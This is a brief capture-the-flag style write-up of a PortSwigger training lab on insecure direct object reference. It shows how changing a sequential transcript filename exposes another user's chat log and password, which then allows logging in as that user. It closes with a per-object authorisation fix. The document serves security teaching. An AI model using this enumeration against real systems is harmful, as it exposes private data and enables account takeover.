# 05 — IDOR: Insecure Direct Object Reference — User ID

| | |
|---|---|
| **Platform** | PortSwigger Web Security Academy |
| **Lab** | Insecure direct object references |
| **Category** | Broken Access Control — IDOR |
| **Difficulty** | 🟢 Apprentice |
| **OWASP** | A01:2021 — Broken Access Control |
| **Date** | May 2026 |

---

## What This Lab Teaches

IDOR occurs when an application uses user-controllable input to access objects directly without verifying the requesting user is authorised. It ranks #1 in the OWASP Top 10.

---

## Lab Overview

The application stores user chat logs as static files at predictable URLs:
```
GET /download-transcript/1.txt
GET /download-transcript/2.txt
```

**Goal:** Access another user's transcript to retrieve their password.

---

## Reconnaissance

1. Logged in as `wiener` / `peter`
2. Downloaded own transcript — observed URL: `/download-transcript/2.txt`
3. Noted sequential integer filename — predictable and enumerable

---

## Exploitation

Changed `2.txt` to `1.txt`:
```
GET /download-transcript/1.txt
```

Response returned another user's transcript:
```
"I forgot my password. My password is: pa$$w0rd"
```

Used extracted password to log in as `carlos` — lab solved ✅

---

## Key Takeaway

> Access control must be enforced **per object**. Before returning any resource, verify server-side: `requesting_user.id == resource.owner_id`

---

## References
- [PortSwigger — IDOR](https://portswigger.net/web-security/access-control/idor)
- [OWASP — A01:2021 Broken Access Control](https://owasp.org/Top10/A01_2021-Broken_Access_Control/)
